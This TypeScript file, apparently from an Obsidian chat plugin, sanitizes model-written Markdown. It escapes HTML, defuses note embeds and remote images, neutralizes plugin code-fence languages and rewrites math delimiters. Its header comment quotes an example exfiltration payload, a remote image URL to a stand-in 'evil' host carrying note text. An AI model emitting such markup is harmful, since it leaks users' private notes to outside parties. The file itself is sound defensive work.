import { t } from '../i18n';

/**
 * Makes model-written Markdown safe to render in the chat with Obsidian's
 * Markdown renderer.
 *
 * Threats handled:
 * - Data exfiltration through remote images (`![](https://evil/?q=<note text>)`)
 *   which the renderer would fetch automatically.
 * - Raw HTML (`<img>`, `<iframe>`, event handlers, …).
 * - Embeds (`![[Other note]]`) that would pull unshared note content into the view.
 * - Code blocks whose language triggers a plugin processor (e.g. `dataviewjs`),
 *   which could execute code or query the vault.
 *
 * Math stays renderable for MathJax: `\(…\)` and `\[…\]` are rewritten to
 * Obsidian's `$…$` and `$$…$$`, and inside math `<` and `>` become `\lt` and
 * `\gt` instead of HTML entities (which MathJax would print literally).
 */

const SAFE_CODE_LANGUAGES = new Set([
  'text', 'txt', 'plain', 'markdown', 'md', 'js', 'javascript', 'ts', 'typescript', 'jsx', 'tsx', 'json', 'yaml', 'yml',
  'toml', 'ini', 'xml', 'html', 'css', 'scss', 'python', 'py', 'bash', 'sh', 'shell', 'powershell', 'ps1', 'sql', 'java',
  'kotlin', 'c', 'cpp', 'csharp', 'cs', 'go', 'rust', 'ruby', 'php', 'swift', 'dart', 'diff', 'latex', 'tex', 'r',
]);

const FENCE = /^([ \t]{0,3})(`{3,}|~{3,})(.*)$/;

interface MathState {
  /** Closing delimiter of a display formula that spans lines, if one is open. */
  display: '$$' | '\\]' | null;
}

/**
 * Sanitizes Markdown produced by the model before it is rendered.
 *
 * @param markdown - Untrusted Markdown text.
 * @returns Markdown without raw HTML, remote or local embeds, with neutralized code block languages and normalized math delimiters.
 */
export function sanitizeChatMarkdown(markdown: string): string {
  const lines = markdown.replace(/\r\n?/g, '\n').split('\n');
  const out: string[] = [];
  let fence: { marker: string } | null = null;
  const math: MathState = { display: null };

  for (const line of lines) {
    const fenceMatch = FENCE.exec(line);
    if (fence) {
      if (fenceMatch && fenceMatch[2][0] === fence.marker[0] && fenceMatch[2].length >= fence.marker.length && fenceMatch[3].trim() === '') {
        fence = null;
      }
      out.push(line);
      continue;
    }
    if (fenceMatch && !math.display) {
      fence = { marker: fenceMatch[2] };
      const info = fenceMatch[3].trim().split(/\s+/)[0]?.toLowerCase() ?? '';
      const language = SAFE_CODE_LANGUAGES.has(info) ? info : info.length > 0 ? 'text' : '';
      out.push(`${fenceMatch[1]}${fenceMatch[2]}${language}`);
      continue;
    }
    out.push(sanitizeLine(line, math));
  }
  if (math.display) {
    out.push('$$');
  }
  if (fence) {
    out.push(fence.marker);
  }
  return out.join('\n');
}

/**
 * Makes formula source safe without breaking it: `<` and `>` become MathJax's
 * `\lt` and `\gt`, so no HTML tag can start inside math.
 *
 * @param tex - Formula source.
 * @returns Escaped formula source.
 */
export function escapeMath(tex: string): string {
  return tex.replace(/</g, '\\lt ').replace(/>/g, '\\gt ');
}

function sanitizeLine(line: string, math: MathState): string {
  let out = '';
  let text = '';
  const flush = (): void => {
    out += sanitizeText(text);
    text = '';
  };
  let i = 0;
  while (i < line.length) {
    if (math.display) {
      const end = line.indexOf(math.display, i);
      if (end === -1) {
        out += escapeMath(line.slice(i));
        return out;
      }
      out += `${escapeMath(line.slice(i, end))}$$`;
      i = end + math.display.length;
      math.display = null;
      continue;
    }
    const ch = line[i];
    const next = line[i + 1];
    if (ch === '`') {
      const run = /^`+/.exec(line.slice(i))?.[0] ?? '`';
      const close = findCodeSpanEnd(line, i + run.length, run.length);
      if (close !== -1) {
        flush();
        out += line.slice(i, close + run.length);
        i = close + run.length;
      } else {
        text += run;
        i += run.length;
      }
      continue;
    }
    if (ch === '\\' && (next === '$' || next === '\\')) {
      text += ch + next;
      i += 2;
      continue;
    }
    if (ch === '\\' && next === '[') {
      flush();
      out += '$$';
      math.display = '\\]';
      i += 2;
      continue;
    }
    if (ch === '\\' && next === '(') {
      const close = line.indexOf('\\)', i + 2);
      if (close !== -1) {
        flush();
        out += `$${escapeMath(line.slice(i + 2, close).trim())}$`;
        i = close + 2;
        continue;
      }
    }
    if (ch === '$' && next === '$') {
      flush();
      out += '$$';
      math.display = '$$';
      i += 2;
      continue;
    }
    if (ch === '$') {
      const close = findInlineMathEnd(line, i + 1);
      if (close !== -1) {
        flush();
        out += `$${escapeMath(line.slice(i + 1, close))}$`;
        i = close + 1;
        continue;
      }
    }
    text += ch;
    i++;
  }
  flush();
  return out;
}

/** CommonMark code span: closed by a backtick run of exactly the opening length. */
function findCodeSpanEnd(line: string, from: number, length: number): number {
  let i = from;
  while (i < line.length) {
    if (line[i] !== '`') {
      i++;
      continue;
    }
    let j = i;
    while (j < line.length && line[j] === '`') {
      j++;
    }
    if (j - i === length) {
      return i;
    }
    i = j;
  }
  return -1;
}

/**
 * Inline math as Obsidian (and Pandoc) detect it: the opening `$` is followed
 * by a non-space, the closing `$` is preceded by a non-space and not followed
 * by a digit, so prices like "$5 and $10" stay text.
 */
function findInlineMathEnd(line: string, from: number): number {
  if (from >= line.length || /\s/.test(line[from])) {
    return -1;
  }
  for (let i = from; i < line.length; i++) {
    if (line[i] === '\\') {
      i++;
      continue;
    }
    if (line[i] === '$') {
      if (/\s/.test(line[i - 1]) || /\d/.test(line[i + 1] ?? '')) {
        return -1;
      }
      return i;
    }
  }
  return -1;
}

function imageLabel(alt: string): string {
  return t('chat.image', { alt: alt || t('chat.imageUntitled') });
}

function sanitizeText(text: string): string {
  // Escaping "<" is enough to prevent any HTML tag; ">" stays so blockquotes keep working.
  return text
    .replace(/</g, '&lt;')
    .replace(/!\[\[([^\]]*)\]\]/g, '[[$1]]')
    .replace(/!\[([^\]]*)\]\(([^)]*)\)/g, (_m, alt: string, url: string) => `[${imageLabel(alt)}](${url})`)
    .replace(/!\[([^\]]*)\]\[([^\]]*)\]/g, (_m, alt: string, ref: string) => `[${imageLabel(alt)}][${ref}]`);
}
